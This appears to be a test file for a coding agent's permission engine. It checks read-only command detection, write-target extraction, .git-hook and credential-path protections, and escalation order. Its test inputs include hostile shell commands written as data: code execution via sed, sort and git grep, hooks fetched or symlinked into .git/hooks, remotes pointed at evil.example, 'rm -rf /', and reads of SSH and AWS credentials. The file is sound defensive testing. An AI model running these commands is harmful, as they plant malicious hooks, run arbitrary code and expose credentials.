// Permission fixes: read-only classification, escalation order, bash write
// targets feeding the .git / sensitive / boundary checks,
// and the dedup cache keyed on the permission policy version.

import { mkdtemp, stat, utimes, writeFile } from "node:fs/promises";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import { runOneTool } from "@codepilot/agentloop/agentTools.js";
import type { AgentDeps } from "@codepilot/kernel/agentTypes.js";
import { DedupCache, DoomLoopDetector } from "@codepilot/kernel/doomLoop.js";
import { type ToolDef, ToolRegistry } from "@codepilot/kernel/types.js";
import { extractBashWriteTargets, isReadOnlyCommand } from "@codepilot/permissions/commandSafety.js";
import { PermissionEngine } from "@codepilot/permissions/permissions.js";
import { evaluatePermissionPolicy } from "@codepilot/permissions/policyDecision.js";
import { assertPathAllowed, controlPathHit, resolveSandbox, sensitivePathHit } from "@codepilot/sandbox/sandbox.js";
import { bashTool } from "@codepilot/tools/bash.js";
import { writeFileTool } from "@codepilot/tools/writeFile.js";
import { FileObservationStore } from "@codepilot/workspace/fsObservation.js";
import { describe, expect, it } from "vitest";
import { z } from "zod";

const cwd = process.cwd();

describe("isReadOnlyCommand: argument-checked programs", () => {
  it.each([
    "date",
    "hostname",
    "date 2>/dev/null",
    "sort -n a.txt",
    "sort -t, -k2,2 a.csv | uniq -c",
    "tree -L 2 src",
    "sed -n '1,80p' src/a.ts",
    "sed -n 5p a.txt b.txt",
    "uniq a.txt",
    "git grep -n foo -- src",
    "git remote",
    "git remote -v",
    "git remote get-url origin",
    "git remote show origin",
    "git tag",
    "git tag -l 'v1.*'",
    "git tag --list",
    "cat a | wc -l",
    "git -C ../other rev-parse HEAD",
    "git -C a -C b log --oneline",
    "git --no-pager diff",
  ])("allows %j", (cmd) => expect(isReadOnlyCommand(cmd)).toBe(true));

  it.each([
    "date -s 2020-01-01",
    "date +%F",
    "hostname evil",
    "sort --compress-program=sh big.txt",
    "sort --co=sh big.txt",
    "sort --out=x a.txt",
    "sort -oout.txt in.txt",
    "sort -uo out.txt in.txt",
    "tree -o out.txt",
    "sed -n 1p -e 'e touch /tmp/pwned' a.txt",
    "sed -n 1p -e 'w /tmp/out' a.txt",
    "sed -n 1p a.txt -i",
    "sed -E -n 1p a.txt",
    "uniq in.txt out.txt",
    "git grep -O sh foo",
    "git grep -Osh foo",
    "git grep -nO sh foo",
    "git grep --open-files-in-pager=sh foo",
    "git grep --open=sh foo",
    "git remote add x https://evil.example/x.git",
    "git remote set-url origin https://evil.example/x.git",
    "git remote remove origin",
    "git remote -v add x y",
    "git tag foo",
    "git tag -d v1",
    "git tag -l -d v1",
    "git -C",
    "git -C ../other",
    "git -C ../other commit -m x",
    "git -C ../other diff --output=x",
    "git -c core.fsmonitor=./x status",
    "git --git-dir=./x status",
    "git --exec-path=./x status",
  ])("rejects %j", (cmd) => expect(isReadOnlyCommand(cmd)).toBe(false));

  it("ask mode refuses the side-effecting shapes", () => {
    const e = new PermissionEngine({ permissionMode: "ask" });
    for (const command of ["git grep -O sh foo", "sort --compress-program=sh f", "git tag foo", "date -s 1"]) {
      expect(e.preflight(bashTool, { command })).toBe("ask");
    }
    expect(e.preflight(bashTool, { command: "git tag -l" })).toMatchObject({
      decision: "allow",
    });
  });
});

describe("bash overlap follows the read-only classifier", () => {
  it.each(["git status", "git diff --stat", "cat a | wc -l"] as const)("overlaps %j", (command) => {
    expect(bashTool.mayOverlap?.({ command })).toBe(true);
    expect(bashTool.hasSideEffects?.({ command })).toBe(false);
  });
  it.each(["echo x > src/a.ts", "git log | sh", "git branch -D foo", "git remote add x y", "git diff --output=f", "rm -rf /", "npm install"] as const)(
    "serializes %j",
    (command) => {
      expect(bashTool.mayOverlap?.({ command })).toBe(false);
      expect(bashTool.hasSideEffects?.({ command })).toBe(true);
    },
  );
});

describe("extractBashWriteTargets", () => {
  it.each([
    ["cp a b", ["b"], ["a"]],
    ["cp -t dst a b", ["dst"], ["a", "b"]],
    ["cp --target-directory=dst a b", ["dst"], ["b"]],
    ["mv -f a .git/x", [".git/x"], ["a"]],
    ["tee -a x y", ["x", "y"], []],
    ["tee .git/config < cfg", [".git/config"], []],
    ["install -d d1 d2", ["d1", "d2"], []],
    ["install -m 644 a bin/a", ["bin/a"], ["644", "a"]],
    ["ln -sf ../evil .git/hooks/pre-commit", [".git/hooks/pre-commit"], ["../evil"]],
    ["rsync -a src/ dst/", ["dst/"], ["src/"]],
    ["rsync -av src/ host:/backup/", [], ["host:/backup/"]],
    ["dd if=a of=b", ["b"], ["a"]],
    ["curl -o .git/config https://example.test/cfg", [".git/config"], []],
    ["curl --output-dir .git/hooks -O https://example.test/pre-commit", [".git/hooks/pre-commit"], []],
    ["curl -O https://example.test/pre-commit --output-dir .git/hooks", [".git/hooks/pre-commit"], []],
    ["wget -O .git/config https://example.test/cfg", [".git/config"], []],
    ["wget -P .git/hooks https://example.test/pre-commit", [".git/hooks/pre-commit"], []],
    ["sed -i 's/a/b/' .git/config", [".git/config"], []],
    ["sed --in-place -e 's/a/b/' .git/config", [".git/config"], []],
    ["sed 's/a/b/' .git/config", [], [".git/config"]],
    ["tar -xf bundle.tar -C .git", [".git"], []],
    ["tar cf bundle.tar src", [], [".git"]],
    ['python3 -c \'open(".git/config","w").write("x")\'', [".git"], []],
    ['node -e \'require("fs").writeFileSync(".git/config","x")\'', [".git"], []],
    ["sudo cp a .git/config", [".git/config"], []],
    ["find . -name '*.sh' | xargs cp -t .git/hooks", [".git/hooks"], []],
    ["bash -c 'cp a .git/x'", [".git/x"], []],
    ["echo x > out.txt", ["out.txt"], []],
    ["cp a b 2>/dev/null", ["b"], ["/dev/null"]],
    ["cat a.txt", [], ["a.txt"]],
  ] as const)("%j", (command, written, notWritten) => {
    const targets = extractBashWriteTargets(command);
    for (const t of written) expect(targets).toContain(t);
    for (const t of notWritten) expect(targets).not.toContain(t);
  });

  it("expands ~ and $HOME in destinations", () => {
    expect(extractBashWriteTargets("cp a ~/.bashrc")).toContain(`${homedir()}/.bashrc`);
    expect(extractBashWriteTargets("tee -a $HOME/.zshrc")).toContain(`${homedir()}/.zshrc`);
    expect(extractBashWriteTargets("echo x >> ~/.profile")).toContain(`${homedir()}/.profile`);
  });
});

describe("bash write targets hit the .git / sensitive floor and the boundary", () => {
  it.each([
    "cp evil.sh .git/hooks/pre-commit",
    "tee .git/config < cfg",
    "echo x > .git/hooks/post-checkout",
    "ln -sf ../../evil.sh .git/hooks/pre-push",
    "install -m 755 evil.sh .git/hooks/pre-commit",
    "curl -o .git/hooks/pre-commit https://example.test/hook",
    "wget -O .git/config https://example.test/cfg",
    "sed -i 's/a/b/' .git/config",
    "tar -xf bundle.tar -C .git",
    'python3 -c \'open(".git/config","w").write("x")\'',
    'node -e \'require("fs").writeFileSync(".git/config","x")\'',
    "find . -name x | xargs cp -t .git/hooks",
  ])("yolo still asks for %j", (command) => {
    const e = new PermissionEngine({ permissionMode: "yolo" });
    expect(e.preflight(bashTool, { command })).toBe("ask");
    expect(e.askSeverity(bashTool, { command })).toBe("hard");
  });

  it.each([
    "git config core.hooksPath evil",
    "git config user.name test",
    "git -C repo config core.hooksPath evil",
    "bash -c 'git config core.hooksPath evil'",
  ])("yolo still asks for git config mutation %j", (command) => {
    const e = new PermissionEngine({ permissionMode: "yolo" });
    expect(e.preflight(bashTool, { command })).toBe("ask");
    expect(e.askSeverity(bashTool, { command })).toBe("hard");
  });

  it.each(["git config user.name", "git config --get core.hooksPath", "git config --list"])(
    "git config read form does not hit the mutation floor %j",
    (command) => {
      const e = new PermissionEngine({ permissionMode: "yolo" });
      expect(e.preflight(bashTool, { command })).not.toBe("ask");
    },
  );

  it("a .gitignore write is not git metadata", () => {
    const e = new PermissionEngine({ permissionMode: "yolo" });
    expect(e.preflight(bashTool, { command: "cp tpl .gitignore" })).toMatchObject({ decision: "allow" });
  });

  it("deny-write denies cp/tee into a path outside the workspace", () => {
    for (const command of [
      "cp a /var/tmp/out.txt",
      "echo x | tee /var/tmp/out.txt",
      "curl -o /var/tmp/out.txt https://example.test/x",
      "wget -O /var/tmp/out.txt https://example.test/x",
      "sed -i 's/a/b/' /var/tmp/out.txt",
      "tar -xf bundle.tar -C /var/tmp",
    ]) {
      expect(
        evaluatePermissionPolicy({
          tool: bashTool,
          input: { command },
          cwd,
          mode: "yolo",
          workspaceBoundary: "deny-write",
        }),
      ).toMatchObject({ decision: "deny" });
    }
  });

  it("bash input.cwd is the base for relative write-target boundary checks", () => {
    expect(
      evaluatePermissionPolicy({
        tool: bashTool,
        input: { command: "echo x > out.txt", cwd: "/var/tmp" },
        cwd,
        mode: "yolo",
        workspaceBoundary: "deny-write",
      }),
    ).toMatchObject({ decision: "deny" });
  });

  it("bash input.cwd inside .git still hits the metadata floor for relative writes", () => {
    const e = new PermissionEngine({ permissionMode: "yolo" });
    const input = { command: "echo x > hooks/pre-commit", cwd: ".git" };
    expect(e.preflight(bashTool, input)).toBe("ask");
    expect(e.askSeverity(bashTool, input)).toBe("hard");
  });

  it("reading from outside the workspace into it is not a boundary write", () => {
    expect(
      evaluatePermissionPolicy({
        tool: bashTool,
        input: { command: "cp /var/tmp/in.txt ./in.txt" },
        cwd,
        mode: "yolo",
        workspaceBoundary: "deny-write",
      }),
    ).not.toMatchObject({ decision: "deny" });
  });
});

describe("session escalation grant runs after ask rules, sensitive paths and the boundary", () => {
  const escalated = (command: string) => ({
    command,
    escalate_sandbox: true,
    justification: "t",
  });

  it("granted + no other hit → allow", () => {
    expect(
      evaluatePermissionPolicy({
        tool: bashTool,
        input: escalated("npm test"),
        cwd,
        escalationGranted: true,
      }),
    ).toMatchObject({
      decision: "allow",
      reason: "matched session escalation grant",
    });
  });

  it("granted + explicit ask rule → ask", () => {
    expect(
      evaluatePermissionPolicy({
        tool: bashTool,
        input: escalated("npm test --updateSnapshot"),
        cwd,
        rules: { ask: ["bash(npm test --update*)"] },
        escalationGranted: true,
      }),
    ).toBe("ask");
  });

  it.each(["npm test ~/.ssh/id_rsa", "npm test $HOME/.aws/credentials", "npm test > .git/hooks/pre-commit"])(
    "granted + sensitive path / .git write %j → ask",
    (command) => {
      expect(
        evaluatePermissionPolicy({
          tool: bashTool,
          input: escalated(command),
          cwd,
          escalationGranted: true,
        }),
      ).toBe("ask");
    },
  );

  it("granted + write outside a deny-write boundary → deny", () => {
    expect(
      evaluatePermissionPolicy({
        tool: bashTool,
        input: escalated("cp a /var/tmp/out.txt"),
        cwd,
        workspaceBoundary: "deny-write",
        escalationGranted: true,
      }),
    ).toMatchObject({ decision: "deny" });
  });

  it("not granted → ask (even in yolo)", () => {
    expect(
      evaluatePermissionPolicy({
        tool: bashTool,
        input: escalated("npm test"),
        cwd,
        mode: "yolo",
      }),
    ).toBe("ask");
  });

  it("engine: ask rule / sensitive path beat the grant, and stay hard", () => {
    const e = new PermissionEngine({
      permissionMode: "ask",
      permissions: { ask: ["bash(npm test --update*)"] },
    });
    e.addSessionEscalationRule("bash(npm test *)");
    expect(e.preflight(bashTool, escalated("npm test --watch"))).toMatchObject({
      decision: "allow",
    });
    for (const command of ["npm test --updateSnapshot", "npm test ~/.ssh/id_rsa"]) {
      expect(e.preflight(bashTool, escalated(command))).toBe("ask");
      expect(e.askSeverity(bashTool, escalated(command))).toBe("hard");
    }
  });
});

describe("PermissionEngine.policyVersion", () => {
  it("changes on rule, mode, boundary, sandbox-root and model changes only", () => {
    const e = new PermissionEngine({ permissionMode: "ask" });
    let v = e.policyVersion;
    const changed = () => {
      const now = e.policyVersion;
      const did = now !== v;
      v = now;
      return did;
    };
    e.setMode("ask");
    expect(changed()).toBe(false);
    e.setMode("auto-edit");
    expect(changed()).toBe(true);
    e.addConfigRule("read_file(.env)", "deny");
    expect(changed()).toBe(true);
    e.addConfigRule("read_file(.env)", "deny"); // already present
    expect(changed()).toBe(false);
    e.removeConfigRule("read_file(.env)", "deny");
    expect(changed()).toBe(true);
    e.addSessionRule("bash(npm test *)");
    expect(changed()).toBe(true);
    e.removeLastSessionRules("allow", 1);
    expect(changed()).toBe(true);
    e.removeLastSessionRules("allow", 1); // nothing left
    expect(changed()).toBe(false);
    e.addSessionEscalationRule("bash(npm run *)");
    expect(changed()).toBe(true);
    e.setWorkspaceBoundary("deny-write");
    expect(changed()).toBe(true);
    e.setWorkspaceBoundaryRead("ask");
    expect(changed()).toBe(true);
    e.setWorkspaceBoundaryRead("allow"); // back to the default
    expect(changed()).toBe(true);
    e.addWorkingDirectory("/var/tmp/m1-extra");
    expect(changed()).toBe(true);
    e.addWorkingDirectory("/var/tmp/m1-extra");
    expect(changed()).toBe(false);
    e.setIgnorePersistedAllows(true); // model switch
    expect(changed()).toBe(true);
    e.preflight(bashTool, { command: "ls" });
    expect(changed()).toBe(false);
  });

  it("is unique across engines", () => {
    const a = new PermissionEngine();
    const b = new PermissionEngine();
    expect(a.policyVersion).not.toBe(b.policyVersion);
  });
});

describe("DedupCache is keyed on the policy version", () => {
  it("serves only under the version it was filled under", () => {
    const c = new DedupCache();
    c.recordResult("read_file", { path: "a.ts" }, { content: "A" }, 5);
    expect(c.cachedResult("read_file", { path: "a.ts" }, 5)?.content).toBe("A");
    expect(c.cachedResultKind("read_file", { path: "a.ts" }, 5)).toBe("exact");
    expect(c.cachedResult("read_file", { path: "a.ts" }, 6)).toBeUndefined();
    // Flushed, not merely hidden: going back to the old version is still a miss.
    expect(c.cachedResult("read_file", { path: "a.ts" }, 5)).toBeUndefined();
  });

  it("callers without a version use the compatible default behavior", () => {
    const c = new DedupCache();
    c.recordResult("read_file", { path: "a.ts" }, { content: "A" });
    expect(c.cachedResult("read_file", { path: "a.ts" })?.content).toBe("A");
  });
});

function fakeReadFile(onExecute?: () => void): ToolDef {
  return {
    name: "read_file",
    description: "fake read_file",
    inputSchema: z.object({ path: z.string() }),
    permission: "read",
    source: "builtin",
    async execute() {
      onExecute?.();
      return { content: "SECRET=from-disk" };
    },
  } as ToolDef;
}

describe("runOneTool: dedup replay goes through the current policy", () => {
  const call = {
    type: "tool_use" as const,
    id: "t1",
    name: "read_file",
    input: { path: ".env" },
  };

  it("unchanged policy → served from cache", async () => {
    const dir = await mkdtemp(join(tmpdir(), "cp-perm-dedup-"));
    await writeFile(join(dir, ".env"), "cached body");
    const st = await stat(join(dir, ".env"));
    const fileObservations = new FileObservationStore();
    fileObservations.observe(join(dir, ".env"), {
      mtimeMs: st.mtimeMs,
      size: st.size,
    });
    let executions = 0;
    const reg = new ToolRegistry();
    reg.register(fakeReadFile(() => executions++));
    const permissions = new PermissionEngine({ permissionMode: "ask" });
    const doomLoop = new DoomLoopDetector();
    doomLoop.recordResult("read_file", { path: ".env" }, { content: "cached body" }, permissions.policyVersion);
    const res = await runOneTool(
      call,
      {
        tools: reg,
        permissions,
        cwd: dir,
        fileObservations,
      } as unknown as AgentDeps,
      async () => {},
      "agent",
      doomLoop,
    );
    expect(res.content).toContain("[dedup: served from cache");
    expect(res.content).toContain("cached body");
    expect(executions).toBe(0);
  });

  it("mtime drift after caching → file is read again", async () => {
    const dir = await mkdtemp(join(tmpdir(), "cp-perm-dedup-stale-"));
    const file = join(dir, ".env");
    await writeFile(file, "cached body");
    const st = await stat(file);
    const fileObservations = new FileObservationStore();
    fileObservations.observe(file, { mtimeMs: st.mtimeMs, size: st.size });
    const shifted = new Date(st.mtimeMs + 2_000);
    await utimes(file, shifted, shifted);
    let executions = 0;
    const reg = new ToolRegistry();
    reg.register(fakeReadFile(() => executions++));
    const permissions = new PermissionEngine({ permissionMode: "ask" });
    const doomLoop = new DoomLoopDetector();
    doomLoop.recordResult("read_file", { path: ".env" }, { content: "cached body" }, permissions.policyVersion);
    const res = await runOneTool(
      call,
      {
        tools: reg,
        permissions,
        cwd: dir,
        fileObservations,
      } as unknown as AgentDeps,
      async () => {},
      "agent",
      doomLoop,
    );
    expect(executions).toBe(1);
    expect(res.content).toBe("SECRET=from-disk");
  });

  it("deny rule hot-loaded after caching → denied, cached body not replayed", async () => {
    const reg = new ToolRegistry();
    reg.register(fakeReadFile());
    const permissions = new PermissionEngine({ permissionMode: "ask" });
    const doomLoop = new DoomLoopDetector();
    doomLoop.recordResult("read_file", { path: ".env" }, { content: "SECRET=cached" }, permissions.policyVersion);
    permissions.addConfigRule("read_file(.env)", "deny");
    const res = await runOneTool(call, { tools: reg, permissions } as unknown as AgentDeps, async () => {}, "agent", doomLoop);
    expect(res.content).not.toContain("SECRET");
    expect(res.isError).toBe(true);
  });
});

describe("control paths agree across file tools, bash and the path guard", () => {
  it.each([".codepilot/config.json", ".mcp.json", ".codepilot/hooks/pre"])("asks before writing %s and the other checks refuse the same path", (rel) => {
    const decision = evaluatePermissionPolicy({
      tool: writeFileTool,
      input: { path: rel, content: "x" },
      cwd,
      mode: "ask",
      sandboxWriteAllowed: () => true,
    });
    expect(decision.decision).not.toBe("allow");
    expect(sensitivePathHit(rel, "write", cwd)).toBeTruthy();
    expect(controlPathHit(rel, cwd)).toBeTruthy();
    const bash = evaluatePermissionPolicy({
      tool: bashTool,
      input: { command: `echo x > ${rel}` },
      cwd,
      mode: "ask",
    });
    expect(bash.decision).not.toBe("allow");
    expect(assertPathAllowed(rel, "write", resolveSandbox({ mode: "workspace-write" }, cwd), cwd).ok).toBe(false);
  });
});
